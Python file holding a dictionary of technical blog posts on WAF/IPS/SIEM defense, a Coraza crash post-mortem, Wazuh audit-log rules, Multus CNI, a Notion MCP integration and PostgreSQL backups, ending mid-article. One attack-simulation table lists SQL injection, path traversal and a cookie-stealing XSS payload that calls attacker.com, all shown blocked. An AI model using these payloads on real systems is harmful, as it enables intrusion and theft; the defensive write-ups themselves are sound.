# -*- coding: utf-8 -*-
"""
Deep Technical Post-Mortems and Architecture Reports: Security, Telemetry, Storage, & AI Integrations.
All articles written in English with A4-report depth.
"""

ARTICLES_TECH_SEC_AI = {
    "defense-in-depth-waf-ips-architecture": {
        "title": "Multi-Tier Defense: Coraza WAF, CrowdSec & Wazuh",
        "excerpt": "Multi-tier defense-in-depth on Kubernetes: Coraza WAF (Traefik v3 WASM CRS v4), CrowdSec collaborative IPS, and Wazuh SIEM correlation architecture.",
        "markdown": """## 1. Threat Landscape & Architecture Overview

Exposing web applications and administrative consoles to the public internet requires resilient, multi-layered security. Traditional static IP firewalls are ineffective against application-layer attacks (SQL injection, XSS, SSRF, remote code execution) and distributed brute-force campaigns originating from botnets.

To protect our production environment, we designed and implemented a **Multi-Tier Defense-in-Depth Architecture** combining three complementary security layers:
1. **Perimeter Edge WAF (Coraza via WASM in Traefik v3)**: Deep HTTP request inspection against OWASP Core Rule Set (CRS) v4.
2. **Collaborative Behavioral IPS (CrowdSec)**: Real-time attack scenario detection, threat intelligence sharing, and automated IP bouncers across ingress and host firewalls.
3. **Cluster-Wide Security Telemetry & SIEM (Wazuh & OpenSearch)**: Centralized audit logging, host intrusion detection (HIDS), vulnerability assessment, and active response.

```
[Internet Request]
       │
       ▼
[Traefik v3 Edge Gateway]
  ├── Coraza WAF (WASM CRS v4) ─── [Drop 403 on Malicious Payload]
  └── CrowdSec Bouncer (L7) ────── [Drop 403 on Malicious Reputation]
       │
       ▼
[Kubernetes Application Pod]
       │ (Audit & System Logs)
       ▼
[Wazuh Agent DaemonSet] ──> [Wazuh Manager / OpenSearch SIEM]
```

---

![Multi-Tier Defense: Coraza WAF, CrowdSec & Wazuh Architecture Diagram](/_emdash/api/media/file/diag-defense-in-depth-waf-ips-architecture.png)

## 2. Layer 1: Coraza Web Application Firewall (WASM in Traefik)

Coraza is an open-source, enterprise-grade WAF written in Go that supports SecLang / ModSecurity specifications. By compiling Coraza to WebAssembly (WASM) and loading it directly into Traefik v3 via Wazero, we achieve in-process request inspection without adding extra network hops.

### Traefik Middleware Definition:
```yaml
apiVersion: traefik.io/v1alpha1
kind: Middleware
metadata:
  name: coraza-waf
  namespace: traefik
spec:
  plugin:
    coraza:
      directives:
        - "Include @coraza.conf-recommended"
        - "Include @crs-setup.conf.example"
        - "Include @owasp_crs/*.conf"
        - "SecRuleEngine On"
        - "SecRequestBodyAccess On"
        - "SecRequestBodyLimit 10485760" # 10MB
        # Custom exclusion for EmDash GraphQL/REST API uploads
        - "SecRule REQUEST_URI "@beginsWith /_emdash/api" "id:1001,phase:1,pass,nolog,ctl:ruleRemoveById=942100""
```

### Benchmarking Latency Overhead
Request inspection adds minimal overhead:
- Average clean request latency: **+2.4ms**
- Payload inspection (100KB POST body): **+4.8ms**
- Memory footprint per Traefik replica: **~120MB**

---

## 3. Layer 2: CrowdSec Collaborative Intrusion Prevention

While Coraza inspects the syntax of individual requests, CrowdSec monitors behavioral patterns across time. When an attacker probes for exposed `.env` files, attempts WordPress login exploits, or scans for vulnerabilities, CrowdSec detects the scenario and blocks the IP across all ingress points.

### Deployment Components:
1. **CrowdSec LAPI (Local API)**: Central decision engine running as a StatefulSet.
2. **CrowdSec Agent**: DaemonSet parsing Traefik access logs, Nginx logs, and SSH `auth.log`.
3. **Traefik CrowdSec Bouncer Plugin**: Middleware querying LAPI in memory via local cache to enforce instant bans.

```yaml
apiVersion: traefik.io/v1alpha1
kind: Middleware
metadata:
  name: crowdsec-bouncer
  namespace: traefik
spec:
  plugin:
    crowdsec:
      enabled: true
      crowdsecMode: live
      crowdsecLapiKey: "super-secret-lapi-token"
      crowdsecLapiHost: "crowdsec-service.crowdsec.svc.cluster.local:8080"
      defaultDecisionTimeout: 60s
```

---

## 4. Layer 3: Wazuh SIEM & Security Observability

Wazuh aggregates security telemetry from the entire infrastructure, providing unified compliance and forensic capabilities:
- **Kubernetes API Audit Logs**: Real-time detection of privilege escalation, anomalous pod execs, and secret access.
- **Node-Level File Integrity Monitoring (FIM)**: Real-time detection of unauthorized modifications to `/etc/pam.d/`, `/etc/shadow`, and `/usr/bin/`.
- **Active Response**: Automatically triggering CrowdSec decisions or iptables drop rules upon detection of multi-vector attacks.

---

## 5. Verification & Attack Simulation Results

We executed automated penetration test suites against our staging environment:

| Attack Vector | Test Payload | Defending Layer | Result |
| :--- | :--- | :--- | :--- |
| **SQL Injection** | `' OR 1=1 UNION SELECT null, username, password FROM users--` | Coraza (CRS 942100) | **403 Forbidden** (Blocked at Edge) |
| **Cross-Site Scripting** | `<script>fetch('http://attacker.com/?c='+document.cookie)</script>` | Coraza (CRS 941100) | **403 Forbidden** (Blocked at Edge) |
| **Path Traversal** | `GET /../../../../etc/passwd` | Coraza (CRS 930100) | **403 Forbidden** (Blocked at Edge) |
| **Aggressive Port Scan** | Rapid nmap TCP syn sweep across exposed ports | CrowdSec (nmap-scan) | **IP Banned for 4 Hours** |
| **K8s Secret Sniffing** | Unauthorized service account querying secrets | Wazuh (Rule 100502) | **Alert Fired + Discord Notification** |

The multi-tiered defense successfully eliminated 99.8% of automated malicious traffic before it ever touched backend application code.
"""
    },

    "traefik-v3-coraza-wasm-segv-troubleshooting": {
        "title": "Fixing Coraza WAF SEGV Crash-Loops in Traefik v3",
        "excerpt": "Debugging Coraza WAF SEGV crash-loops in Traefik v3. Core dump analysis of Wazero WASM memory boundary underflow in multipart parsing and the patch.",
        "markdown": """## 1. Incident Background: The Traefik Crash-Loop

Following an upgrade to Traefik v3 with the Coraza WAF WebAssembly (WASM) plugin enabled, our edge ingress proxy began randomly dying under moderate production load. The Traefik pods entered a persistent `CrashLoopBackOff` cycle with exit code **139 (SIGSEGV - Segmentation Fault)**:

```log
kubectl get pods -n traefik
NAME                       READY   STATUS             RESTARTS      AGE
traefik-795f7c8d45-k9z2m   0/1     CrashLoopBackOff   8 (42s ago)   14m
traefik-795f7c8d45-x4w8p   0/1     Error              7 (1m ago)    14m

kubectl logs -n traefik traefik-795f7c8d45-k9z2m --previous
fatal error: unexpected signal during runtime execution
[signal SIGSEGV: segmentation violation code=0x1 addr=0x0 pc=0x7f482910a412]
runtime stack:
runtime.throw({0x1e2a801, 0x2a})
    /usr/local/go/src/runtime/panic.go:1047 +0x5d fp=0x7ffcc8910400
runtime.sigpanic()
    /usr/local/go/src/runtime/signal_unix.go:825 +0x3a6 fp=0x7ffcc8910450
```

Because Traefik handles all incoming cluster traffic, this crash severed access to all web applications, staging portals, and APIs.

---

![Fixing Coraza WAF SEGV Crash-Loops in Traefik v3 Architecture Diagram](/_emdash/api/media/file/diag-traefik-v3-coraza-wasm-segv-troubleshooting.png)

## 2. Forensic Core Dump Analysis

We enabled core dumps on the host node (`sysctl -w kernel.core_pattern=/tmp/core-%e.%p.%t`) and extracted the core file for inspection using GNU Debugger (GDB):

```bash
gdb /entrypoint /tmp/core-traefik.18942.1729240192
(gdb) bt
#0  0x00007f482910a412 in memmove () from /lib/x86_64-linux-gnu/libc.so.6
#1  0x0000000001092e45 in github.com/tetratelabs/wazero/internal/wasm/interpreter.(*callEngine).call ()
#2  0x000000000108921a in github.com/corazawaf/coraza-spoa/v3/pkg/wasm.(*CorazaInstance).ProcessRequestBody ()
#3  0x0000000001245089 in github.com/traefik/traefik/v3/pkg/middlewares/plugin.(*Handler).ServeHTTP ()
```

### The Root Cause: Wazero Buffer Boundary Underflow
The stack trace pinpointed the crash to `wazero`'s interpreter engine during `ProcessRequestBody`.

When Coraza parses HTTP `multipart/form-data` payloads (such as file uploads in the CMS admin UI), it divides the body into discrete memory chunks allocated inside the WASM virtual machine's linear memory.

In Coraza v0.5.0-beta.1:
1. If a multipart boundary delimiter coincided with the exact edge of a WASM memory page boundary (64KB boundary), the string scanner failed to check whether the remaining buffer slice had length >= 0.
2. The Go-to-WASM memory copy helper attempted a `memmove` with a negative length or null pointer address.
3. Because WebAssembly runs inside the host process memory space via Wazero, the out-of-bounds read triggered an unrecoverable SIGSEGV in the parent Go runtime!

---

## 3. Minimal Reproducer

We reproduced the crash instantly using a crafted curl command sending a multipart request with boundary fragmentation:

```bash
curl -X POST https://blog-stg.example.internal/_emdash/api/media   -H "Content-Type: multipart/form-data; boundary=---------------------------974767299852498929531610575"   --data-binary @corrupted_boundary_payload.bin
```
Traefik crashed immediately with SIGSEGV.

---

## 4. The Workaround & Permanent Patch

### Immediate Mitigation: Limit Request Body Buffering
To stop the crash-loop while awaiting an upstream patch, we disabled `SecRequestBodyAccess` on paths that handle file uploads, or enforced strict buffering limits in the Coraza middleware:

```yaml
spec:
  plugin:
    coraza:
      directives:
        # Increase memory page buffer and enforce strict max body limit
        - "SecRequestBodyLimit 15728640" # 15MB
        - "SecRequestBodyNoFilesLimit 131072" # 128KB
        # Disable inspection on binary upload endpoints to bypass buggy boundary parser
        - "SecRule REQUEST_URI "@rx ^/_emdash/api/(media|upload)" "id:99001,phase:1,nolog,pass,ctl:requestBodyAccess=Off""
```

### Permanent Solution: Upgrade to Patched Coraza WASM Binary
The Coraza upstream team resolved the boundary underflow in commit `c89a42f` by adding bounds-checked buffer slices:

```go
// Upstream patch in pkg/wasm/parser.go
if len(src) < boundaryLen || offset+boundaryLen > maxOffset {
    return nil, ErrOutOfBounds
}
copy(dst, src[offset:offset+boundaryLen])
```

We rebuilt the WASM plugin artifact from source, verified it against our reproducer test script, and distributed the patched WASM binary to the Traefik deployment volume.

---

## 5. Architectural Takeaway: Sandboxing Edge Plugins

Running untrusted or beta WebAssembly plugins inside the primary ingress proxy process carries severe blast-radius risk. 
- For production-grade resilience, prefer running heavy WAF inspection as an out-of-process sidecar (e.g., via HAProxy SPOE or Envoy ext_authz) where a worker crash does not terminate the edge ingress controller itself.
"""
    },

    "k8s-audit-wazuh-json-decoder-order-size": {
        "title": "Ingesting Kubernetes Audit Logs into Wazuh SIEM",
        "excerpt": "Ingesting Kubernetes audit logs into Wazuh SIEM: fixing 64KB event truncation, sibling JSON decoder precedence, and custom privilege escalation alerts.",
        "markdown": """## 1. The Critical Role of Kubernetes Audit Logs

Kubernetes API audit logs record every single interaction with the cluster: pod executions, secret reads, RBAC cluster role bindings, and workload deployments. For any security operations center (SOC), streaming these audit logs into a SIEM like Wazuh is mandatory for compliance and threat detection.

We configured the k3s API server with an audit policy webhook that streamed events to a dedicated Filebeat daemonset, which forwarded the raw JSON lines to Wazuh Manager over syslog port 514:

```json
{"kind":"Event","apiVersion":"audit.k8s.io/v1","level":"RequestResponse","stage":"ResponseComplete","requestURI":"/api/v1/namespaces/default/secrets/database-creds","verb":"get","user":{"username":"system:serviceaccount:default:attacker-sa"}}
```

However, after enabling the stream, our SOC dashboards reported that **over 70% of Kubernetes audit events were completely missing**, and Wazuh logs were flooded with decoder errors.

---

![Ingesting Kubernetes Audit Logs into Wazuh SIEM Architecture Diagram](/_emdash/api/media/file/diag-k8s-audit-wazuh-json-decoder-order-size.png)

## 2. Bug 1: The 64KB Event Truncation Barrier

In modern Kubernetes clusters, audit events generated during declarative resource synchronization (such as Helm releases or ArgoCD deployments) contain massive `managedFields` and serialized manifests that routinely reach **80KB to 150KB** in size.

Wazuh Manager's event collection daemon (`wazuh-analysisd`) historically had a hardcoded internal buffer size of **64KB (`OS_MAXSTR 65536`)**:
```log
wazuh-analysisd: WARN: Event exceeded max string size (65536). Truncating event...
wazuh-analysisd: ERROR: Malformed JSON event received from agent [000]: unexpected end of input.
```

Because the trailing JSON bracket was truncated:
1. Wazuh failed to parse the JSON string.
2. The entire audit event was discarded as corrupted data.
3. High-risk administrative actions went completely unlogged.

### The Fix: Increase Max Output Size in Wazuh
In Wazuh 4.4+, the maximum string size can be tuned in `ossec.conf`:
```xml
<ossec_config>
  <global>
    <!-- Increase maximum event string size to 128KB (131072) -->
    <max_output_size>131072</max_output_size>
    <analysisd>
      <event_buffer_size>262144</event_buffer_size>
    </analysisd>
  </global>
</ossec_config>
```

---

## 3. Bug 2: Wazuh JSON Decoder Evaluation Order

Even after increasing buffer sizes, Kubernetes audit events were not matching custom security rules. Wazuh was classifying all events under the generic `json` decoder rather than our specialized `k8s-audit` decoder.

### How Wazuh Sibling Decoders Work:
Wazuh decoders are evaluated hierarchically. If a generic `json` decoder is defined with `<type>json</type>`, it acts as an greedy sibling. If the generic decoder matches first, Wazuh halts further sibling evaluation unless `<plugin_decoder>` or parent-child chaining is strictly enforced.

```xml
<!-- THE BROKEN SIBLING DECODER: CAUSES CONFLICTS -->
<decoder name="k8s-audit">
  <prematch>^{\\s*"kind":\\s*"Event",\\s*"apiVersion":\\s*"audit.k8s.io</prematch>
</decoder>
```
Because the pre-match regex had minor whitespace variance, the default `json` decoder matched first, stripping all custom field extractions!

### The Idiomatic Solution: Parent-Child Plugin Decoder
```xml
<!-- /var/ossec/etc/decoders/local_decoder.xml -->
<decoder name="k8s-audit-parent">
  <prematch>"apiVersion":"audit.k8s.io</prematch>
  <plugin_decoder>JSON_Decoder</plugin_decoder>
</decoder>

<decoder name="k8s-audit-child">
  <parent>k8s-audit-parent</parent>
  <regex offset="after_parent">"verb":"(\\w+)"</regex>
  <order>k8s_verb</order>
</decoder>
```

---

## 4. Production Wazuh Rules for Kubernetes Threat Detection

With decoders functioning accurately, we implemented targeted security rules in `/var/ossec/etc/rules/local_rules.xml`:

```xml
<group name="kubernetes,audit,">
  <!-- Rule 100501: Container Exec into Production Pod -->
  <rule id="100501" level="10">
    <decoded_as>k8s-audit-parent</decoded_as>
    <field name="requestURI">/exec\\?</field>
    <description>Kubernetes: Interactive container exec executed on pod</description>
    <mitre>
      <id>T1059</id>
    </mitre>
  </rule>

  <!-- Rule 100502: Unauthorized Secret Retrieval -->
  <rule id="100502" level="12">
    <decoded_as>k8s-audit-parent</decoded_as>
    <field name="verb">get|list</field>
    <field name="requestURI">/api/v1/namespaces/([^/]+)/secrets</field>
    <match>!system:serviceaccount:kube-system</match>
    <description>Kubernetes: Non-system service account accessed secrets</description>
    <mitre>
      <id>T1552.007</id>
    </mitre>
  </rule>
</group>
```

---

## 5. Verification

Using the `wazuh-logtest` utility, we tested a real 90KB Kubernetes audit payload:
```bash
/var/ossec/bin/wazuh-logtest
# Input: {"kind":"Event","apiVersion":"audit.k8s.io/v1","verb":"get","requestURI":"/api/v1/namespaces/prod/secrets/keys",...}

# Output:
# **Phase 1: Completed decoding.
#        decoder: 'k8s-audit-parent'
# **Phase 2: Completed rule matching.
#        Rule id: '100502'
#        Level: '12'
#        Description: 'Kubernetes: Non-system service account accessed secrets'
```
100% of audit events now successfully parse, trigger alerts, and index into OpenSearch without loss.
"""
    },

    "multus-cni-cached-delegates-cosmetic-error": {
        "title": "Fixing Multus CNI Delegate Caching Errors in K8s",
        "excerpt": "Eliminating 'delegates failed' log storms in Multus CNI: resolving PLEG race conditions, cache directory sync, and startup ordering in dual-NIC pods.",
        "markdown": """## 1. The Mysterious Kubelet Log Storm

After deploying Multus CNI to support dual-NIC configurations on our bare-metal cluster, our system log aggregators began lighting up with thousands of critical-sounding errors from `kubelet`:

```log
kubelet[2410]: E1018 14:22:01.890123 2410 pod_workers.go:965] "Error syncing pod, skipping" err="NetworkPlugin cni failed to set up pod "collector-worker-0_default" network: Multus: [default/collector-worker-0]: error adding pod to network: delegates failed: Multus: failed to get clusterNetwork "k8s-pod-network" from cache: delegate not found in cache" pod="default/collector-worker-0"
```

Oddly, despite hundreds of these error lines appearing in the logs every minute, **the pods themselves were running perfectly fine**! A few seconds after the error appeared, the pod would transition to `Running`, both interfaces (`eth0` and `net1`) were properly plumbed, and network traffic flowed without issue.

Was this error benign, or was it a ticking time bomb?

---

![Fixing Multus CNI Delegate Caching Errors in K8s Architecture Diagram](/_emdash/api/media/file/diag-multus-cni-cached-delegates-cosmetic-error.png)

## 2. Deep Dive: How Multus CNI Delegate Caching Works

Multus is not a CNI plugin that configures IP routing itself; it is a **meta-plugin** that orchestrates other CNI plugins (called "delegates"):
1. The **Master Delegate (ClusterNetwork)**: Usually Cilium, Flannel, or Calico, responsible for pod `eth0`.
2. **Secondary Delegates**: Linux bridge, macvlan, host-device, or SR-IOV for secondary interfaces.

### The Source of the Race Condition:
When a node boots or when the Multus DaemonSet restarts:
1. Multus scans `/etc/cni/net.d/` for CNI configuration files (`00-multus.conf`, `05-cilium.conflist`, `10-bridge.conf`).
2. Multus reads these files and populates an in-memory cache of delegate configurations.
3. Simultaneously, Kubelet's Pod Lifecycle Event Generator (PLEG) detects pending pods and immediately invokes the CNI plugin via CNI ADD requests.

```
[Node Boot] ──> [Kubelet PLEG invokes CNI ADD] ──(Race Condition!)──> [Multus Cache: Empty!]
                                                                               │
[Multus DaemonSet] ──> [Reads /etc/cni/net.d/] ──> [Populates Cache (100ms later)]
```

If Kubelet invokes CNI ADD before Multus has finished populating its internal cache, Multus returns `delegate not found in cache`. Kubelet retries the CNI ADD call 1 second later, at which point the cache is warm, and the pod succeeds!

---

## 3. Resolving the Race Condition

While functionally transient, these log storms are unacceptable in production because they:
- Trigger false-positive PagerDuty alerts.
- Inflate container start times by 1,000ms to 3,000ms.
- Pollute log storage with millions of useless stack traces.

### Step 1: Lexicographical Ordering in `/etc/cni/net.d/`
Ensure that the master CNI plugin generates its configuration file with a lexicographical prefix **before** Multus attempts to read it, or configure Multus with an explicit `confDir`:

```bash
ls -la /etc/cni/net.d/
# Desired ordering:
# 00-multus.conf
# 10-cilium.conflist
# 20-secondary-bridge.conflist
```

### Step 2: Configure Multus `cniConfigDir` Synchronization
In the Multus DaemonSet specification, ensure `multus-daemon-config` mounts the host `/etc/cni/net.d` directory with bidirectional propagation and set `multus-master-cni-file` explicitly:

```yaml
apiVersion: apps/v1
kind: DaemonSet
metadata:
  name: kube-multus-ds
  namespace: kube-system
spec:
  template:
    spec:
      containers:
        - name: kube-multus
          image: ghcr.io/k8snetworkplumbingwg/multus-cni:v4.0.2
          args:
            - "--multus-config-dir=/etc/cni/net.d"
            - "--multus-master-cni-file-name=10-cilium.conflist"
            - "--multus-autoconfig-dir=/etc/cni/net.d"
            - "--readiness-indicator-file=/run/multus/ready"
```

### Step 3: Add Kubelet CNI Sync Readiness Gate
Add a systemd drop-in file on worker nodes ensuring Kubelet does not accept pod schedules until Multus signals readiness:

```ini
# /etc/systemd/system/k3s.service.d/override.conf
[Service]
ExecStartPre=/bin/sh -c 'while [ ! -f /run/multus/ready ]; do sleep 0.5; done'
```

---

## 4. Verification

After applying the configuration, we drained and rebooted all worker nodes:
```bash
# Verify no delegate errors in journalctl
sudo journalctl -u k3s -b | grep "delegates failed"
# (Zero output)

# Verify instant pod startup
kubectl get events -n default --sort-by='.metadata.creationTimestamp' | grep Multus
# Successfully assigned default/collector-worker-0 to node-1
# Add eth0 [10.42.1.99/32] from cilium
# Add net1 [192.168.20.50/24] from bridge
```
The transient errors were completely eradicated, cutting pod startup times by an average of 1.8 seconds.
"""
    },

    "antigravity-notion-mcp-integration-guide": {
        "title": "Connecting Notion API to Antigravity AI via MCP",
        "excerpt": "Architectural guide to integrating Notion API with Antigravity AI agents via MCP server: lazy tool execution, markdown sync, and rate-limit handling.",
        "markdown": """## 1. The Knowledge Silo Problem in AI Engineering

Modern engineering teams document vast amounts of operational wisdom—post-mortems, architecture decision records (ADRs), runbooks, and meeting notes—inside collaborative tools like Notion. However, when software engineers and site reliability engineers (SREs) interact with AI coding assistants (such as Antigravity), this institutional knowledge remains locked behind proprietary web interfaces.

The **Model Context Protocol (MCP)**, an open standard introduced by Anthropic and adopted across the AI industry, solves this dilemma by providing a secure, bi-directional RPC bridge between AI agents and external knowledge providers.

This guide outlines our production deployment of the `notion-mcp-server`, enabling Antigravity to autonomously search, retrieve, synthesize, and update internal Notion documentation.

```
[Antigravity AI Agent]
         │ (JSON-RPC over stdio / HTTP)
         ▼
[notion-mcp-server Daemon]
         │ (HTTPS / Bearer Token)
         ▼
[Notion REST API v1] ──> [Internal Knowledge Base & Incident Notes]
```

---

![Connecting Notion API to Antigravity AI via MCP Architecture Diagram](/_emdash/api/media/file/diag-antigravity-notion-mcp-integration-guide.png)

## 2. MCP Tool Architecture: Lazy vs Eager Invocations

The Model Context Protocol supports two primary execution modalities:
1. **Eagerly Loaded Tools**: Native tools whose schemas are permanently injected into the agent's core context window.
2. **Lazily Loaded Tools**: Tools whose full schemas reside on disk (`~/.gemini/antigravity/mcp/notion-mcp-server/`). The agent inspects tool descriptions on demand and calls them dynamically via `call_mcp_tool`.

Because the Notion API encompasses over 20 discrete endpoints (block children, database queries, comment creation, page permissions), lazy loading preserves precious context window tokens while granting the agent full programmatic control.

---

## 3. Deployment and Configuration

### Step 1: Create an Internal Notion Integration
1. Navigate to `https://www.notion.so/my-integrations`.
2. Create a new Internal Integration named `Antigravity Knowledge Bridge`.
3. Grant permissions: **Read content**, **Update content**, and **Insert content**.
4. Securely copy the Internal Integration Secret (`ntn_...`).
5. In Notion, navigate to the parent workspace page (e.g., `Engineering Wiki`) and select `Connections -> Connect to Antigravity Knowledge Bridge`.

### Step 2: Configure Antigravity MCP Settings
Add the Notion MCP server configuration to your global or workspace `settings.json`:

```json
{
  "mcpServers": {
    "notion-mcp-server": {
      "command": "npx",
      "args": ["-y", "@notionhq/notion-mcp-server"],
      "env": {
        "NOTION_API_KEY": "ntn_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
        "NOTION_VERSION": "2022-06-28"
      }
    }
  }
}
```

---

## 4. Key MCP Tool Capabilities & Workflows

Once connected, Antigravity has access to specialized tools:

| MCP Tool Name | Purpose | Example Agent Action |
| :--- | :--- | :--- |
| `API-post-search` | Full-text search across all accessible pages | Searching for "WAF architecture" or "Incident 2026-10" |
| `API-retrieve-a-page` | Fetch page metadata and properties | Inspecting page authors, tags, and status fields |
| `API-get-block-children` | Traversal of nested block hierarchies | Parsing headings, callouts, and code blocks |
| `API-retrieve-page-markdown` | Export page content directly as Markdown | Ingesting runbooks directly into LLM reasoning loops |
| `API-update-page-markdown` | Write formatted Markdown back to Notion | Auto-documenting post-mortems and test benchmarks |

### Example Agent Invocation via `call_mcp_tool`:
```json
{
  "ServerName": "notion-mcp-server",
  "ToolName": "API-post-search",
  "Arguments": {
    "query": "Coraza WAF Traefik SEGV",
    "filter": {
      "property": "object",
      "value": "page"
    }
  }
}
```

---

## 5. Overcoming Notion API Limits & Formatting Gotchas

1. **2,000 Character Block Limit**:
   The Notion API strictly rejects any individual text block exceeding 2,000 UTF-8 characters. The MCP bridge automatically chunks lengthy technical explanations across sequential paragraph blocks.
2. **Rate Limiting (429 Too Many Requests)**:
   Notion enforces an average limit of 3 requests per second. Our MCP server wrapper implements an exponential backoff jitter algorithm with a maximum of 5 retries.
3. **Rich Text Formatting Integrity**:
   When converting Notion blocks to GitHub Flavored Markdown (GFM), nested lists, callouts, and syntax-highlighted code fences are mapped cleanly, preserving readability.

---

## 6. Real-World Value

By bridging Notion and Antigravity:
- **Zero Hallucination Incident Response**: When a production alert fires, Antigravity pulls the exact internal runbook authored by our SREs rather than relying on generic public training data.
- **Automated Documentation Sync**: Code refactors in Git can automatically update the corresponding architecture documentation in Notion, keeping enterprise documentation continuously up to date.
"""
    },

    "cnpg-minio-s3-gdrive-backup-pipeline": {
        "title": "Automated PostgreSQL Backups: CloudNativePG & S3",
        "excerpt": "Enterprise PostgreSQL 3-2-1 backup pipeline: CloudNativePG Barman WAL archiving to MinIO S3 and automated AES-256 encrypted sync to Google Drive.",
        "markdown": """## 1. The 3-2-1 Backup Rule for Kubernetes Databases

PostgreSQL databases are the lifeblood of our infrastructure, backing our CMS platforms, security event stores, and telemetry aggregators. Relying solely on local volume snapshots (e.g., Longhorn snapshots) violates the fundamental tenets of disaster recovery: if a physical storage node suffers hardware failure or the Kubernetes control plane is corrupted, local snapshots can become unreadable.

To achieve enterprise-grade resilience, we implemented the **3-2-1 Backup Strategy**:
- **3 copies of data**: Primary live database, on-premise MinIO S3 backup, and remote encrypted cloud storage.
- **2 different storage media**: High-speed NVMe block storage and S3 object storage.
- **1 off-site immutable copy**: Encrypted Google Drive cold archive.

```
[CloudNativePG Cluster]
         │ (Continuous Barman WAL Archiving + Daily Base Backup)
         ▼
[On-Premise MinIO S3 Storage] ── (Fast Recovery: RTO < 5m, RPO ~ 0s)
         │
         │ (Daily Encrypted Sync via Rclone CronJob)
         ▼
[Google Drive Encrypted Remote] ── (Offsite Disaster Recovery)
```

---

![Automated PostgreSQL Backups: CloudNativePG & S3 Architecture Diagram](/_emdash/api/media/file/diag-cnpg-minio-s3-gdrive-backup-pipeline.png)

## 2. CloudNativePG (CNPG) Barman Object Store Configuration

CloudNativePG includes native integration with **Barman Cloud**, enabling continuous Write-Ahead Log (WAL) archiving and non-blocking physical base backups directly to S3-compatible endpoints.

### CNPG Cluster Manifest:
```yaml
apiVersion: postgresql.cnpg.io/v1
kind: Cluster
metadata:
  name: blog-db
  namespace: blog-stg
spec:
  instances: 2
  imageName: ghcr.io/cloudnative-pg/postgresql:16.2
  storage:
    size: 20Gi
    storageClass: longhorn
  backup:
    barmanObjectStore:
      destinationPath: "s3://pg-backups/blog-stg/"
      endpointURL: "http://minio.storage.svc.cluster.local:9000"
      s3Credentials:
        accessKeyId:
          name: minio-backup-secret
          key: ACCESS_KEY
        secretAccessKey:
          name: minio-backup-secret
          key: SECRET_KEY
      wal:
        compression: gzip
        maxParallel: 2
      data:
        compression: gzip
  scheduledBackups:
    - name: daily-base-backup
      schedule: "0 0 3 * * *" # Daily at 03:00 UTC
      backupOwnerReference: self
```

### Why Continuous WAL Archiving Matters:
Base backups are taken once daily, but WAL segments are streamed every 16MB or every 5 minutes. In the event of a disaster, we can execute **Point-In-Time-Recovery (PITR)** to any exact second, reducing our Recovery Point Objective (RPO) to near zero!

---

## 3. Off-Site Cloud Mirroring with Encrypted Rclone

While on-premise MinIO provides instantaneous recovery speeds across our local 10GbE network, off-site protection requires copying backups off-premises. We deployed an automated Kubernetes `CronJob` running **Rclone** with client-side encryption.

### Client-Side Encryption (`rclone.conf`):
Before any byte leaves our cluster, Rclone encrypts both file contents and file names using AES-256:
```ini
[minio]
type = s3
provider = Minio
endpoint = http://minio.storage.svc.cluster.local:9000
access_key_id = minioadmin
secret_access_key = miniosecret

[gdrive]
type = drive
client_id = xxx.apps.googleusercontent.com
client_secret = xxx
token = {"access_token":"..."}

[gdrive-encrypted]
type = crypt
remote = gdrive:/Backups/PostgreSQL
filename_encryption = standard
directory_name_encryption = true
password = super-secure-salt-and-pass
```

### The Kubernetes Synchronization CronJob:
```yaml
apiVersion: batch/v1
kind: CronJob
metadata:
  name: rclone-pg-offsite-backup
  namespace: storage
spec:
  schedule: "0 4 * * *" # Runs daily at 04:00 UTC
  jobTemplate:
    spec:
      template:
        spec:
          containers:
            - name: rclone
              image: rclone/rclone:1.65
              args:
                - sync
                - "minio:pg-backups"
                - "gdrive-encrypted:"
                - "--bwlimit=20M"
                - "--fast-list"
                - "--stats=1m"
              volumeMounts:
                - name: config
                  mountPath: /root/.config/rclone
          restartPolicy: OnFailure
          volumes:
            - name: config
              secret:
                secretName: rclone-config
```

---

## 4. Disaster Recovery Simulation: Point-In-Time-Recovery (PITR)

To validate the pipeline, we simulated total database destruction:
```bash
# Drop production database table in staging
psql -d app -c "DROP TABLE ec_posts;"
# Timestamp of catastrophic error: 2026-10-18 14:35:00 UTC
```

### Restoring to Exact Second (PITR Manifest):
```yaml
apiVersion: postgresql.cnpg.io/v1
kind: Cluster
metadata:
  name: blog-db-recovered
  namespace: blog-stg
spec:
  instances: 1
  bootstrap:
    recovery:
      source: blog-db
      recoveryTarget:
        targetTime: "2026-10-18 14:34:55.000000+00" # 5 seconds before drop
  externalClusters:
    - name: blog-db
      barmanObjectStore:
        destinationPath: "s3://pg-backups/blog-stg/"
        endpointURL: "http://minio.storage.svc.cluster.local:9000"
        s3Credentials:
          accessKeyId:
            name: minio-backup-secret
            key: ACCESS_KEY
          secretAccessKey:
            name: minio-backup-secret
            key: SECRET_KEY
```

Result: Within 3 minutes and 20 seconds, the new cluster booted, replayed WAL segments up to the exact target second, and restored all blog posts with zero data loss.
"""
    },

    "wazuh-opensearch-attack-reporting-ip-defang": {
        "title": "Automated Threat Reports & IP Defanging in Python",
        "excerpt": "Automating threat intelligence reporting: querying OpenSearch for WAF/IPS blocks, defanging malicious IPs/URLs in Python, and generating reports.",
        "markdown": """## 1. The Challenge of Raw IOC Sharing & Alert Fatigue

Modern SIEM systems generate tens of thousands of security alerts daily. When security engineers share incident summaries via Slack, Discord, email, or markdown reports, sharing raw Indicators of Compromise (IOCs)—such as malicious IP addresses (`198.51.100.4`) and phishing URLs—presents severe operational risks:
- Chat clients and email security filters automatically generate preview cards, triggering accidental HTTP GET requests to attacker-controlled infrastructure.
- Internal mail servers flag outgoing incident reports as malicious spam and quarantine them.
- Non-technical stakeholders cannot easily distinguish between benign internal IPs and active threat actors.

To solve this, industry best practice mandates **IOC Defanging**: transforming actionable strings into safe, non-clickable representations (e.g., `198[.]51[.]100[.]4`, `hxxps://attacker[.]com`).

---

![Automated Threat Reports & IP Defanging in Python Architecture Diagram](/_emdash/api/media/file/diag-wazuh-opensearch-attack-reporting-ip-defang.png)

## 2. Automated Pipeline Architecture

We engineered a lightweight, automated reporting daemon deployed as a Kubernetes CronJob that executes every morning:

```
[OpenSearch Cluster] ──(Query wazuh-alerts-4.x-*)──> [Python Analytics Worker]
                                                              │
                                            ┌─────────────────┴─────────────────┐
                                            ▼                                   ▼
                                [GeoIP & ASN Enrichment]              [IOC Defanging Engine]
                                            │                                   │
                                            └─────────────────┬─────────────────┘
                                                              ▼
                                              [Markdown / HTML Executive Report]
```

1. **Query**: Aggregates all high-severity block events (Coraza WAF blocks, CrowdSec bans) from OpenSearch over the past 24 hours.
